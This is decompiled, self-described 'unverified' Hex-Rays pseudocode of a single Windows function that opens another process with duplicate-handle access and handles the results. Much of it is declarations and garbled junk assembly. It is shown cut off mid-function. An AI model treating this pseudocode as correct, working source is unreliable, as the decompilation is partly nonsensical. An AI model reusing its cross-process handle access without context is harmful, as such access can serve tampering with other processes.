// C / Hex-Rays export / saved IDB / unverified pseudocode.
_QWORD *__fastcall Exens_Proc_NtDuplicateObject_QueryInfoProcess_0(__int64 _RCX, _QWORD *a2)
{
  bool v2; // cf
  unsigned __int64 v10; // rbx
  char v11; // si
  bool v12; // zf
  __int64 v15; // rcx
  __int64 v16; // rax
  __int64 v17; // rax
  void *v18; // rcx
  __int128 v19; // xmm0
  volatile signed __int32 *v20; // rbx
  __int64 v21; // r9
  bool v22; // al
  __int64 v23; // rax
  char v24; // al
  __int128 v25; // xmm0
  __int128 v26; // xmm1
  char v27; // cl
  __int64 v29; // rax
  __int64 v30; // rax
  __int64 v31; // rdx
  char v32; // al
  __int128 v33; // rt0
  __int64 v35; // rax
  __int64 v36; // rax
  __int128 v37; // xmm0
  __int128 v39; // xmm0
  __int64 v40; // rax
  void *v41; // rcx
  __int64 v42; // rax
  __int64 v43; // rdx
  volatile signed __int32 *v44; // rbx
  __int64 v46; // rdx
  unsigned int v47; // et0
  __int64 v48; // rcx
  __int64 v49; // rax
  char v52; // cl
  int v53; // ebx
  _DWORD *v54; // rax
  char v55; // r8
  __int16 v59; // r10
  unsigned int v63; // ebx
  unsigned int v64; // r14d
  unsigned int v65; // edx
  unsigned int v66; // r15d
  unsigned int v67; // eax
  unsigned int v68; // r12d
  _DWORD *v69; // rax
  unsigned __int16 v70; // r8
  unsigned __int8 v72; // sp
  unsigned int v75; // r12d
  unsigned int v77; // r15d
  unsigned int v78; // eax
  unsigned int v79; // eax
  unsigned int v80; // edx
  unsigned int v81; // r9d
  __int64 v82; // rbx
  __int64 v83; // rax
  unsigned int v84; // eax
  unsigned __int64 v85; // r9
  char v86; // r10
  char v87; // sf
  unsigned __int16 v89; // r15
  char v90; // cl
  int v91; // eax
  char v92; // cl
  __int64 v93; // rbx
  char v95; // r8
  unsigned int v97; // r14d
  char v99; // r15
  __int64 v101; // rdx
  __int64 v102; // r9
  int v103; // r12d
  _DWORD *v104; // rax
  __int64 v105; // rdx
  unsigned int v106; // r12d
  unsigned int v107; // ecx
  __int64 v108; // r9
  unsigned int v109; // r12d
  __int64 v111; // r9
  char v113; // r8
  __int64 v115; // rdx
  __int16 v116; // r10
  int v120; // r8d
  char v121; // r11
  __int64 v122; // r9
  __int128 v123; // xmm0
  __int128 v124; // xmm1
  PPEB_LDR_DATA Ldr; // rbx
  __int64 v128; // r15
  unsigned __int16 v129; // r14
  unsigned __int64 v134; // rax
  __int64 v135; // rcx
  __int64 v136; // rdx
  void *v137; // r8
  unsigned __int64 v138; // rax
  __int64 v139; // rcx
  __int64 v140; // rdx
  __int64 v141; // r8
  void *v142; // rcx
  __int64 v144; // rcx
  __int128 *v146; // rdi
  __int128 *v147; // r13
  unsigned __int64 v148; // rax
  __int128 *v149; // rdx
  __int64 v153; // r9
  unsigned int v154; // r10d
  __int64 v156; // r11
  unsigned int v157; // r10d
  int v158; // r10d
  __int128 *v161; // rbx
  unsigned __int64 v162; // rax
  __int64 v163; // rcx
  __int64 v164; // rdx
  void *v165; // r8
  unsigned __int64 v166; // rax
  __int64 v167; // rcx
  __int64 v168; // rdx
  __int64 v169; // r8
  void *v170; // rcx
  __int64 v171; // rax
  __int64 v173; // r8
  __int64 v174; // rcx
  __int128 *v176; // rbx
  char *v177; // r13
  __int64 v178; // rax
  __int64 v180; // rax
  __int64 v181; // rcx
  __int64 v182; // rcx
  __int64 v183; // rax
  __int128 *v184; // rbx
  __int64 v185; // rdi
  __int64 v186; // r13
  __int64 v187; // r13
  unsigned int v188; // r9d
  __int64 v189; // r10
  unsigned int v190; // r11d
  unsigned int v191; // r9d
  int v192; // r11d
  __int64 v195; // rcx
  __int64 v196; // rcx
  __int64 v199; // rax
  __int128 v200; // xmm0
  __int128 v201; // xmm1
  __int64 *v204; // rdi
  __int64 v206; // rax
  __int128 v207; // krB0_16
  __int128 v208; // krC0_16
  __int64 v209; // rax
  __int64 v210; // rbx
  __int64 v211; // r14
  _QWORD *v212; // r15
  char v213; // r8
  __int64 v214; // r14
  __int64 v215; // rax
  __int64 v216; // rax
  int v217; // ecx
  __int64 v219; // rcx
  __int64 v220; // r13
  __int64 v221; // r15
  __int64 v222; // rax
  __int128 v223; // xmm0
  __int128 v224; // xmm1
  void *v225; // rax
  __int128 v226; // xmm0
  __int128 v227; // xmm1
  __int64 v228; // rax
  __int64 v229; // r14
  unsigned __int64 v230; // r8
  __int64 UInt32; // rcx
  unsigned __int64 v233; // r13
  char v234; // r9
  int v235; // eax
  __int64 (__fastcall **v236)(__int64, unsigned int *, __int64, __int64 *, __int64, _QWORD, _QWORD); // rax
  __int64 v237; // rbx
  unsigned __int64 v238; // rcx
  unsigned int v239; // r13d
  volatile signed __int32 *v241; // rbx
  __int64 v242; // rax
  __int64 v245; // r8
  __int64 v248; // rdx
  __int64 v249; // rax
  __int64 v250; // rcx
  __int64 v251; // rax
  __int128 v252; // xmm0
  __int128 v253; // xmm1
  __int128 v255; // xmm1
  __int64 v256; // rcx
  __int64 v257; // r14
  _DWORD *v258; // r13
  unsigned int v262; // ebx
  int v263; // r8d
  int v264; // r11d
  unsigned int v266; // edx
  unsigned int v267; // eax
  int v268; // r15d
  unsigned int v269; // r12d
  unsigned int v270; // r12d
  unsigned int v271; // eax
  __int64 (__fastcall *v272)(__int64, _QWORD, __int128 *, __int64, int *); // rax
  __int64 v273; // rax
  _DWORD *v275; // rax
  unsigned int v277; // edx
  __int64 v283; // rdx
  char v284; // r10
  __int64 v286; // rax
  int v287; // eax
  __int64 v288; // rdx
  unsigned int v289; // eax
  __int64 v290; // r9
  unsigned __int64 v291; // rbx
  unsigned __int64 v293; // rcx
  __int64 (__fastcall **v294)(int *, _QWORD, __int128 *, __int64, int *); // rax
  unsigned __int64 v295; // rcx
  unsigned int v296; // edx
  int v297; // eax
  __int64 v298; // r14
  __int128 *v299; // r8
  __int64 v301; // r14
  __int64 v302; // rax
  char v303; // r11
  unsigned int v306; // ebx
  unsigned __int64 v307; // rax
  void *v308; // rcx
  __int64 v309; // rdx
  __int64 v310; // r8
  unsigned __int64 v311; // rax
  __int64 v312; // rcx
  __int64 v313; // rdx
  __int64 v314; // r8
  void *v315; // rcx
  __int64 v317; // rcx
  __int128 *v318; // rsi
  __int128 *v320; // rdi
  __int128 *v321; // rbx
  __int64 v322; // rax
  __int128 *v323; // rdx
  __int64 v324; // r9
  unsigned int v325; // r10d
  unsigned int v326; // r8d
  int v327; // r10d
  __int16 v329; // si
  __int128 *v333; // rsi
  unsigned __int64 v334; // rax
  __int64 v337; // rdx
  __int64 v338; // r8
  unsigned __int64 v339; // rax
  __int64 v340; // rcx
  __int64 v341; // rdx
  __int64 v342; // r8
  void *v343; // rcx
  __int64 v344; // r8
  __int64 v345; // rcx
  __int128 *v346; // rbx
  char *v347; // rsi
  __int64 v348; // rax
  bool v349; // cl
  __int64 v350; // rax
  __int64 v351; // rcx
  __int16 v352; // ax
  __int64 v353; // rcx
  unsigned __int64 v355; // rax
  __int64 v357; // rbx
  unsigned int v358; // r9d
  __int64 v359; // r10
  unsigned int v361; // r9d
  int v364; // r11d
  int v365; // r8d
  __int128 v366; // xmm0
  __int128 v367; // rt0
  __int128 v368; // xmm1
  unsigned __int16 v371; // sp
  __int64 v375; // rcx
  __int64 v376; // rcx
  __int16 v377; // bx
  char v380; // si
  __int64 v381; // rax
  __int64 v382; // rax
  int v383; // ecx
  __int64 v384; // rcx
  __int64 v385; // r14
  __int64 v386; // rax
  __int128 v387; // xmm0
  int v388; // ecx
  __int128 v390; // xmm1
  void (__fastcall ***v392)(_QWORD, __int64); // rcx
  int v395; // ebx
  __int64 v396; // rax
  __int64 v397; // rax
  __int64 v398; // rax
  volatile signed __int32 *v403; // rdi
  char v404; // al
  __int64 v405; // rax
  __int64 v406; // rdx
  __int64 v407; // r14
  __int64 v408; // r15
  unsigned __int64 v409; // r13
  __int64 v410; // rax
  _QWORD *v411; // rcx
  _QWORD *v412; // rdi
  _QWORD *v413; // r14
  _QWORD *v414; // rax
  unsigned __int8 *v416; // rbx
  __int64 v417; // rax
  unsigned __int64 v421; // rdx
  unsigned int v422; // ecx
  unsigned __int8 *v424; // rbx
  __int64 v425; // rax
  unsigned int v426; // r8d
  unsigned int v427; // ecx
  unsigned __int64 v428; // rdx
  __int64 v432; // rax
  __int128 v433; // xmm0
  __int128 v434; // xmm1
  __int64 v435; // rax
  __int64 v436; // rax
  __int64 v437; // rsi
  __int64 v438; // rax
  __int64 v439; // r14
  __int64 v440; // rax
  __int128 v441; // kr170_16
  __int128 v442; // kr180_16
  __int64 v443; // rax
  __int64 v444; // rsi
  _QWORD *v445; // rdi
  _QWORD *v446; // r14
  void (__fastcall ****v448)(_QWORD, __int64); // rbx
  void (__fastcall ****v449)(_QWORD, __int64); // r15
  __int64 v451; // rax
  _QWORD *v453; // rbx
  void **v454; // [rsp+800h] [rbp-8D8h]
  __int64 v455; // [rsp+818h] [rbp-8C0h]
  _OWORD v456[4]; // [rsp+820h] [rbp-8B8h] BYREF
  _QWORD v457[13]; // [rsp+860h] [rbp-878h] BYREF
  char v458; // [rsp+8C8h] [rbp-810h]
  __int128 v459; // [rsp+8D0h] [rbp-808h]
  __int64 v460; // [rsp+8E0h] [rbp-7F8h] BYREF
  __int128 v461; // [rsp+8E8h] [rbp-7F0h] BYREF
  __int128 v462; // [rsp+8F8h] [rbp-7E0h]
  __int128 v463; // [rsp+908h] [rbp-7D0h]
  __int128 v464; // [rsp+918h] [rbp-7C0h]
  __int128 v465; // [rsp+928h] [rbp-7B0h]
  __int128 v466; // [rsp+938h] [rbp-7A0h]
  unsigned __int16 v467; // [rsp+948h] [rbp-790h]
  int v468; // [rsp+94Ah] [rbp-78Eh]
  __int16 v469; // [rsp+94Eh] [rbp-78Ah]
  __int64 v470; // [rsp+950h] [rbp-788h]
  __int128 v471; // [rsp+958h] [rbp-780h]
  __int128 v472; // [rsp+968h] [rbp-770h]
  __int128 v473; // [rsp+978h] [rbp-760h]
  unsigned __int8 v474; // [rsp+988h] [rbp-750h]
  _DWORD v475[3]; // [rsp+989h] [rbp-74Fh]
  unsigned __int64 v476; // [rsp+998h] [rbp-740h]
  unsigned __int8 v477; // [rsp+A38h] [rbp-6A0h]
  int v478; // [rsp+A40h] [rbp-698h]
  _DWORD v479[2]; // [rsp+A48h] [rbp-690h]
  __int128 v480; // [rsp+A50h] [rbp-688h]
  _QWORD *v481; // [rsp+A60h] [rbp-678h]
  __int64 v482; // [rsp+A68h] [rbp-670h]
  __int128 v483; // [rsp+A70h] [rbp-668h] BYREF
  __int128 v484; // [rsp+A80h] [rbp-658h]
  char v485; // [rsp+A90h] [rbp-648h]
  __int128 v486; // [rsp+AA0h] [rbp-638h] BYREF
  __int128 v487; // [rsp+AB0h] [rbp-628h]
  __int128 v488; // [rsp+AC0h] [rbp-618h]
  __int128 v489; // [rsp+AD0h] [rbp-608h] BYREF
  __int128 v490; // [rsp+AE0h] [rbp-5F8h]
  __int128 v491; // [rsp+AF0h] [rbp-5E8h]
  __int128 v492; // [rsp+B00h] [rbp-5D8h]
  void *v493; // [rsp+B10h] [rbp-5C8h]
  __int128 v494; // [rsp+B18h] [rbp-5C0h] BYREF
  __int128 v495; // [rsp+B28h] [rbp-5B0h]
  char v496; // [rsp+B38h] [rbp-5A0h]
  _OWORD v497[3]; // [rsp+B40h] [rbp-598h] BYREF
  __int128 v498; // [rsp+B70h] [rbp-568h]
  char v499; // [rsp+BE8h] [rbp-4F0h]
  __int64 v500; // [rsp+BF8h] [rbp-4E0h]
  _BYTE v501[152]; // [rsp+C00h] [rbp-4D8h] BYREF
  char v502; // [rsp+C98h] [rbp-440h]
  _DWORD v503[4]; // [rsp+CA0h] [rbp-438h] BYREF
  __int128 v504[3]; // [rsp+CB0h] [rbp-428h] BYREF
  __int128 v505; // [rsp+CE0h] [rbp-3F8h] BYREF
  __int128 v506; // [rsp+CF0h] [rbp-3E8h]
  _BYTE v507[144]; // [rsp+D00h] [rbp-3D8h] BYREF
  __int128 v508; // [rsp+D98h] [rbp-340h] BYREF
  __int128 v509; // [rsp+DA8h] [rbp-330h]
  char v510; // [rsp+DB8h] [rbp-320h]
  __int64 v511; // [rsp+DC0h] [rbp-318h]
  __int64 v512; // [rsp+DC8h] [rbp-310h]
  __int64 v513; // [rsp+DD0h] [rbp-308h]
  __int64 v514; // [rsp+DD8h] [rbp-300h]
  __int64 v515; // [rsp+DE0h] [rbp-2F8h]
  __int64 v516; // [rsp+DE8h] [rbp-2F0h]
  __int64 v517; // [rsp+DF0h] [rbp-2E8h]
  __int64 v518; // [rsp+DF8h] [rbp-2E0h]
  __int128 v519; // [rsp+E00h] [rbp-2D8h] BYREF
  __int128 v520; // [rsp+E10h] [rbp-2C8h]
  char v521; // [rsp+E20h] [rbp-2B8h]
  __int128 v522; // [rsp+EA0h] [rbp-238h] BYREF
  __int64 v523; // [rsp+EB0h] [rbp-228h]
  unsigned __int64 v524; // [rsp+EB8h] [rbp-220h]
  __int128 v525; // [rsp+EC0h] [rbp-218h] BYREF
  __int128 v526; // [rsp+ED0h] [rbp-208h]
  _BYTE v527[40]; // [rsp+EE0h] [rbp-1F8h] BYREF
  __int128 v528; // [rsp+F08h] [rbp-1D0h]
  __int128 v529; // [rsp+F18h] [rbp-1C0h]
  __int128 v530; // [rsp+F28h] [rbp-1B0h]
  __int128 v531; // [rsp+F38h] [rbp-1A0h]
  __int16 v532; // [rsp+F48h] [rbp-190h]
  int v533; // [rsp+F4Ah] [rbp-18Eh]
  __int16 v534; // [rsp+F4Eh] [rbp-18Ah]
  __int64 v535; // [rsp+F50h] [rbp-188h]
  __int128 v536; // [rsp+F58h] [rbp-180h]
  __int128 v537; // [rsp+F68h] [rbp-170h]
  __int128 v538; // [rsp+F78h] [rbp-160h]
  char v539; // [rsp+F88h] [rbp-150h]
  char v540[7]; // [rsp+F89h] [rbp-14Fh]
  char v541; // [rsp+F90h] [rbp-148h]
  __int64 v542; // [rsp+F98h] [rbp-140h] BYREF
  __int64 v543; // [rsp+FA0h] [rbp-138h]
  __int64 v544; // [rsp+FA8h] [rbp-130h]
  unsigned __int64 v545; // [rsp+FB0h] [rbp-128h]
  char v546; // [rsp+FB8h] [rbp-120h]
  int v547; // [rsp+FC0h] [rbp-118h]
  __int16 v548; // [rsp+FC4h] [rbp-114h]
  void *v549; // [rsp+FC8h] [rbp-110h] BYREF
  __int64 v550; // [rsp+FD0h] [rbp-108h]
  __int64 v551; // [rsp+FD8h] [rbp-100h]
  unsigned __int64 v552; // [rsp+FE0h] [rbp-F8h]
  char v553; // [rsp+FE8h] [rbp-F0h]
  __int64 v554; // [rsp+FF0h] [rbp-E8h]
  __int64 v555; // [rsp+FF8h] [rbp-E0h]
  __int128 v556; // [rsp+1000h] [rbp-D8h] BYREF
  __int128 v557; // [rsp+1010h] [rbp-C8h]
  char v558; // [rsp+1020h] [rbp-B8h]
  __int64 v559; // [rsp+1028h] [rbp-B0h] BYREF
  __int64 v560; // [rsp+1030h] [rbp-A8h]
  __int64 v561; // [rsp+1038h] [rbp-A0h]
  __int64 v562; // [rsp+1040h] [rbp-98h]
  _DWORD v563[2]; // [rsp+1048h] [rbp-90h]
  int v564; // [rsp+1050h] [rbp-88h] BYREF
  __int16 v565; // [rsp+1054h] [rbp-84h]
  __int64 v566; // [rsp+1058h] [rbp-80h]
  _DWORD v567[2]; // [rsp+1060h] [rbp-78h]
  __int64 v568; // [rsp+1068h] [rbp-70h]
  char v569; // [rsp+1076h] [rbp-62h]
  unsigned __int8 v570; // [rsp+1077h] [rbp-61h]
  __int64 v571; // [rsp+1078h] [rbp-60h]

  _BP = BYTE8(_RDI) - (v2 + 54);
  __asm { rcr     bpl, cl }
  v571 = -2i64;
  v481 = a2;
  if ( *(_BYTE *)(_RCX + 116) == 1 )
  {
    v10 = *(unsigned int *)(_RCX + 112);
    v496 = 1;
    v11 = 1;
LABEL_3:
    LODWORD(v493) = v10;
    goto LABEL_495;
  }
  v12 = *(_BYTE *)(_RCX + 104) == 1;
  v566 = _RCX;
  if ( v12 && (*(_BYTE *)(_RCX + 97) & 0x10) != 0 )
  {
    v497[0] = 0i64;
    v29 = *(_QWORD *)(_RCX + 88);
    if ( v29 )
    {
      _InterlockedIncrement((volatile signed __int32 *)(v29 + 8));
      v30 = *(_QWORD *)(_RCX + 88);
    }
    else
    {
      v30 = 0i64;
    }
    v41 = *(void **)(_RCX + 80);
    BYTE8(v497[2]) = 1;
    BYTE8(v504[2]) = 1;
LABEL_313:
    v497[0] = 0i64;
    goto LABEL_315;
  }
  *((_QWORD *)&_RDI + 1) = _RCX + 48;
  if ( *(_BYTE *)(_RCX + 72) == 1 && (~**((_DWORD **)&_RDI + 1) & 0x1040) == 0 )
  {
    v527[4] = *(_BYTE *)(_RCX + 52);
    *(_DWORD *)v527 = **((_DWORD **)&_RDI + 1);
    _CL = (unsigned __int8)v457;
    *(_OWORD *)&v527[8] = 0i64;
    __asm { rcl     cl, cl }
    v15 = v566;
    v16 = *(_QWORD *)(v566 + 64);
    if ( v16 )
    {
      _InterlockedIncrement((volatile signed __int32 *)(v16 + 8));
      *((_QWORD *)&_RDI + 1) = *(_QWORD *)(v15 + 64);
    }
    else
    {
      *((_QWORD *)&_RDI + 1) = 0i64;
    }
    *(_QWORD *)&_RDI = *(_QWORD *)(v15 + 56);
    *(_OWORD *)&v527[8] = _RDI;
    LOBYTE(v528) = 1;
LABEL_59:
    LOBYTE(v463) = 1;
    _RBX = (volatile signed __int32 *)&v461;
    BYTE4(v460) = v527[4];
    LODWORD(v460) = *(_DWORD *)v527;
    v461 = 0i64;
    *(_OWORD *)&v527[8] = 0i64;
    goto LABEL_60;
  }
  v549 = &unk_7FF61F993870;
  Exens_Proc_NtOpenProcess((char)&v549, v456, *(_DWORD *)(v566 + 16), 0x1040u);
  v527[32] = v456[2];
  if ( LOBYTE(v456[2]) == 1 )
  {
    v17 = *((_QWORD *)&v456[0] + 1);
    v18 = *(void **)&v456[0];
    v456[0] = 0i64;
  }
  else
  {
    v19 = v456[1];
    v17 = *((_QWORD *)&v456[0] + 1);
    memset((char *)v456 + 8, 0, 24);
    *(_OWORD *)&v527[16] = v19;
    v18 = &unk_7FF61F98AA68;
  }
  *(_QWORD *)v527 = v18;
  *(_QWORD *)&v527[8] = v17;
  sub_7FF61F3E5FD0(v456);
  if ( v527[32] )
  {
    _R14 = *(__int64 **)v527;
    v20 = *(volatile signed __int32 **)&v527[8];
    v489 = *(_OWORD *)v527;
    *(_OWORD *)v527 = 0i64;
    sub_7FF61F3E5FD0(v527);
    if ( !byte_7FF61FA5B8E8 )
      sub_7FF61F32EF10(&word_7FF61FA5B8F0);
    if ( word_7FF61FA5B8F0 )
    {
      (*(void (__fastcall **)(__int64 *, _OWORD *, __int64, __int128 *, __int64, _QWORD))(*_R14 + 56))(
        _R14,
        v456,
        26i64,
        &v519,
        8i64,
        0i64);
      v527[32] = v456[2];
      if ( !LOBYTE(v456[2]) )
      {
        *(_QWORD *)v527 = &unk_7FF61F98AA68;
        _R15 = *((_QWORD *)&v456[1] + 1);
        _R14 = *(__int64 **)&v456[1];
        *(_QWORD *)&v527[8] = *((_QWORD *)&v456[0] + 1);
        *(_OWORD *)&v527[16] = v456[1];
        v42 = sub_7FF61F55F470(24i64);
        *(_BYTE *)(v42 + 8) = 1;
        *(_DWORD *)(v42 + 16) = -418917238;
        *(_WORD *)(v42 + 20) = 74;
        *(_QWORD *)v42 = &unk_7FF61F98AA70;
        *(_QWORD *)&v456[0] = v42;
        if ( _R14 == (__int64 *)_R15 )
        {
          sub_7FF61F225570(&v527[8], _R14, v456);
        }
        else
        {
          *(_QWORD *)&v456[0] = 0i64;
          *_R14 = v42;
          *(_QWORD *)&v527[16] += 8i64;
        }
        if ( *(_QWORD *)&v456[0] )
          (***(void (__fastcall ****)(_QWORD, __int64))&v456[0])(*(_QWORD *)&v456[0], 1i64);
        v507[32] = 0;
        *(_QWORD *)v507 = &unk_7FF61F98AA68;
        *(_OWORD *)&v507[8] = *(_OWORD *)&v527[8];
        *(_QWORD *)&v507[24] = *(_QWORD *)&v527[24];
        LODWORD(v508) = 81;
        LODWORD(v542) = -1514273378;
        *(_QWORD *)&v486 = 0i64;
        *(_QWORD *)&v456[0] = &v486;
        BYTE8(v456[0]) = 3;
        *(_QWORD *)&v456[1] = &v542;
        *((_QWORD *)&v456[1] + 1) = &v508;
        sub_7FF61F225AF0(v456);
        if ( !(_QWORD)v486 )
        {
          sub_7FF61F2259B0(v456, "NOT FOUND");
          sub_7FF61F7EAA78(v456, &_TI2_AVlogic_error_std__);
LABEL_566:
          sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
        }
        BYTE8(v519) = -127;
        *(_QWORD *)&v519 = &unk_7FF61F98A598;
        LOBYTE(v520) = 3;
        *((_QWORD *)&v520 + 1) = v486;
        sub_7FF61F225100(v527, v507, &v519);
        v200 = *(_OWORD *)&v527[8];
        v201 = *(_OWORD *)&v527[24];
        memset(&v527[8], 0, 32);
        *(_OWORD *)((char *)v497 + 8) = v200;
        *(_OWORD *)((char *)&v497[1] + 8) = v201;
        *(_QWORD *)&v497[0] = &unk_7FF61F98A590;
        BYTE8(v497[2]) = 0;
        *(_QWORD *)v527 = &unk_7FF61F98AA68;
        _CL = BYTE8(v520);
        *(_QWORD *)&v519 = &unk_7FF61F98A598;
        if ( *((_QWORD *)&v520 + 1) )
          (***((void (__fastcall ****)(_QWORD, __int64))&v520 + 1))(*((_QWORD *)&v520 + 1), 1i64);
        if ( (v507[32] & 1) == 0 )
        {
          *(_QWORD *)v507 = &unk_7FF61F98AA68;
          __asm { rcr     r14d, cl }
          _R14 = *(__int64 **)&v507[8];
          if ( *(_QWORD *)&v507[8] )
          {
            v204 = *(__int64 **)&v507[16];
            if ( *(_QWORD *)&v507[8] != *(_QWORD *)&v507[16] )
            {
              do
              {
                if ( *_R14 )
                  (**(void (__fastcall ***)(__int64, __int64))*_R14)(*_R14, 1i64);
                ++_R14;
              }
              while ( _R14 != v204 );
              _R14 = *(__int64 **)&v507[8];
            }
            if ( *(_QWORD *)&v507[24] - (_QWORD)_R14 >= 0x1000ui64 )
            {
              if ( (unsigned __int64)_R14 - *(_R14 - 1) - 8 >= 0x20 )
                sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
              _R14 = (__int64 *)*(_R14 - 1);
            }
            sub_7FF61F55F4AC(_R14);
            v20 = (volatile signed __int32 *)*((_QWORD *)&v489 + 1);
          }
        }
        goto LABEL_29;
      }
      v22 = (_QWORD)v519 != 0i64;
      if ( !v20 )
        goto LABEL_19;
    }
    else
    {
      v22 = 0;
      if ( !v20 )
      {
LABEL_19:
        v20 = 0i64;
LABEL_28:
        LODWORD(v497[0]) = 4160;
        BYTE4(v497[0]) = v22;
        *((_QWORD *)&v497[0] + 1) = _R14;
        *(_QWORD *)&v497[1] = v20;
        BYTE8(v497[2]) = 1;
LABEL_29:
        if ( v20 )
        {
          if ( !_InterlockedDecrement(v20 + 2) )
          {
            (**(void (__fastcall ***)(volatile signed __int32 *))v20)(v20);
            if ( !_InterlockedDecrement(v20 + 3) )
              (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v20 + 8i64))(v20);
          }
        }
        goto LABEL_33;
      }
    }
    _InterlockedIncrement(v20 + 2);
    v20 = (volatile signed __int32 *)*((_QWORD *)&v489 + 1);
    _R14 = (__int64 *)v489;
    goto LABEL_28;
  }
  LODWORD(v486) = 75;
  LODWORD(v508) = -1514273378;
  *(_QWORD *)&v489 = 0i64;
  *(_QWORD *)v507 = &v489;
  v507[8] = 3;
  *(_QWORD *)&v507[16] = &v508;
  *(_QWORD *)&v507[24] = &v486;
  sub_7FF61F225AF0(v507);
  v23 = v489;
  if ( !(_QWORD)v489 )
  {
    sub_7FF61F2259B0(v507, "NOT FOUND");
    sub_7FF61F7EAA78(v507, &_TI2_AVlogic_error_std__);
LABEL_555:
    sub_7FF61F82D2D8(0i64, 0i64, 0i64, 0i64, 0i64);
  }
  BYTE8(v519) = -127;
  *(_QWORD *)&v519 = &unk_7FF61F98A598;
  LOBYTE(v520) = 3;
  LOWORD(v23) = v489;
  *((_QWORD *)&v520 + 1) = v23;
  v24 = sub_7FF61F225100(v456, v527, &v519);
  v25 = *(_OWORD *)((char *)v456 + 8);
  v26 = *(_OWORD *)((char *)&v456[1] + 8);
  memset((char *)v456 + 8, 0, 32);
  _CL = v27 + (v24 ^ (1 << v24));
  __asm { rcr     cl, 0BCh }
  *(_OWORD *)((char *)v497 + 8) = v25;
  *(_OWORD *)((char *)&v497[1] + 8) = v26;
  *(_QWORD *)&v497[0] = &unk_7FF61F98A590;
  BYTE8(v497[2]) = 0;
  *(_QWORD *)&v456[0] = &unk_7FF61F98AA68;
  *(_QWORD *)&v519 = &unk_7FF61F98A598;
  if ( *((_QWORD *)&v520 + 1) )
    (***((void (__fastcall ****)(_QWORD, __int64))&v520 + 1))(*((_QWORD *)&v520 + 1), 1i64);
  sub_7FF61F3E5FD0(v527);
LABEL_33:
  if ( BYTE8(v497[2]) )
  {
    v31 = v566;
    v32 = *(_BYTE *)(v566 + 72);
    *(_BYTE *)(*((_QWORD *)&_RDI + 1) + 4i64) = BYTE4(v497[0]);
    *(_QWORD *)&v33 = (int)_R15;
    *((_QWORD *)&v33 + 1) = v21;
    *(_QWORD *)&_RDI = v33 >> 52;
    LOBYTE(_RDI) = BYTE8(_RDI) | _RDI;
    **((_DWORD **)&_RDI + 1) = v497[0];
    __asm { rcr     rdi, 9Eh }
    *(_QWORD *)&_RDI = v31 + 56;
    if ( v32 == 1 )
    {
      if ( *(_QWORD *)&v497[1] )
      {
        _InterlockedIncrement((volatile signed __int32 *)(*(_QWORD *)&v497[1] + 8i64));
        v35 = *(_QWORD *)&v497[1];
      }
      else
      {
        v35 = 0i64;
      }
      v43 = v566;
      *(_QWORD *)(v566 + 56) = *((_QWORD *)&v497[0] + 1);
      v44 = *(volatile signed __int32 **)(v43 + 64);
      *(_QWORD *)(v43 + 64) = v35;
      if ( v44 )
      {
        if ( !_InterlockedDecrement(v44 + 2) )
        {
          (**(void (__fastcall ***)(volatile signed __int32 *))v44)(v44);
          if ( !_InterlockedDecrement(v44 + 3) )
            (*(void (__fastcall **)(volatile signed __int32 *))(*(_QWORD *)v44 + 8i64))(v44);
        }
      }
    }
    else
    {
      *(_OWORD *)_RDI = 0i64;
      if ( *(_QWORD *)&v497[1] )
      {
        _InterlockedIncrement((volatile signed __int32 *)(*(_QWORD *)&v497[1] + 8i64));
        v40 = *(_QWORD *)&v497[1];
      }
      else
      {
        v40 = 0i64;
      }
      _RCX = *((_QWORD *)&v497[0] + 1);
      v46 = v566;
      *(_QWORD *)(v566 + 56) = *((_QWORD *)&v497[0] + 1);
      *(_QWORD *)(v46 + 64) = v40;
      LOWORD(v47) = _RCX >> 20;
      HIWORD(v47) = (unsigned __int16)v457;
      LOWORD(_RCX) = v47 >> 22;
      __asm { rcl     ch, 8Ch }
      *(_BYTE *)(v46 + 72) = 1;
    }
    v527[4] = *(_BYTE *)(*((_QWORD *)&_RDI + 1) + 4i64);
    *(_DWORD *)v527 = **((_DWORD **)&_RDI + 1);
    *(_OWORD *)&v527[8] = 0i64;
    v48 = v566;
    v49 = *(_QWORD *)(v566 + 64);
    if ( v49 )
    {
      _InterlockedIncrement((volatile signed __int32 *)(v49 + 8));
      *((_QWORD *)&_RDI + 1) = *(_QWORD *)(v48 + 64);
    }
    else
    {
      *((_QWORD *)&_RDI + 1) = 0i64;
    }
    *(_QWORD *)&_RDI = *(_QWORD *)_RDI;
    *(_OWORD *)&v527[8] = _RDI;
    LOBYTE(v528) = 1;
    sub_7FF61F216BD0(v497);
    goto LABEL_59;
  }
  v36 = sub_7FF61F55F470(32i64);
  *(_BYTE *)(v36 + 8) = -123;
  *(_DWORD *)(v36 + 16) = -1762063649;
  *(_WORD *)(v36 + 20) = 214;
  *(_QWORD *)v36 = &unk_7FF61F993278;
  v507[8] = -123;
  *(_QWORD *)v507 = &unk_7FF61F993860;
  v507[16] = 0;
  *(_QWORD *)&v507[24] = v36;
  sub_7FF61F3E6B90(v456, v507);
  v37 = *(_OWORD *)((char *)&v456[1] + 8);
  _RDI = *(_OWORD *)((char *)v456 + 8);
  __asm { rcl     r14d, 26h }
  memset((char *)v456 + 8, 0, 32);
  *(_OWORD *)&v527[8] = _RDI;
  *(_OWORD *)&v527[24] = v37;
  *(_QWORD *)v527 = &unk_7FF61F993858;
  LOBYTE(v528) = 0;
  *(_QWORD *)&v456[0] = &unk_7FF61F98AA68;
  if ( *(_QWORD *)&v507[24] )
    (***(void (__fastcall ****)(_QWORD, __int64))&v507[24])(*(_QWORD *)&v507[24], 1i64);
  sub_7FF61F216BD0(v497);
  LOBYTE(v463) = 0;
  _RBX = (volatile signed __int32 *)&v461;
  v39 = *(_OWORD *)&v527[24];
  memset(&v527[8], 0, 32);
  v462 = v39;
  v460 = (__int64)&unk_7FF61F993858;
LABEL_60:
  v461 = _RDI;
  sub_7FF61F387EE0(v527);
  if ( !(_BYTE)v463 )
  {
    v83 = sub_7FF61F55F470(24i64);
    *(_BYTE *)(v83 + 8) = 1;
    *(_DWORD *)(v83 + 16) = -1762063649;
    *(_WORD *)(v83 + 20) = 225;
    *(_QWORD *)v83 = &unk_7FF61F98AA70;
    *(_QWORD *)&v497[0] = v83;
    if ( *((_QWORD *)&v461 + 1) == (_QWORD)v462 )
    {
      sub_7FF61F225570(&v461, *((_QWORD *)&v461 + 1), v497);
    }
    else
    {
      *(_QWORD *)&v497[0] = 0i64;
      **((_QWORD **)&v461 + 1) = v83;
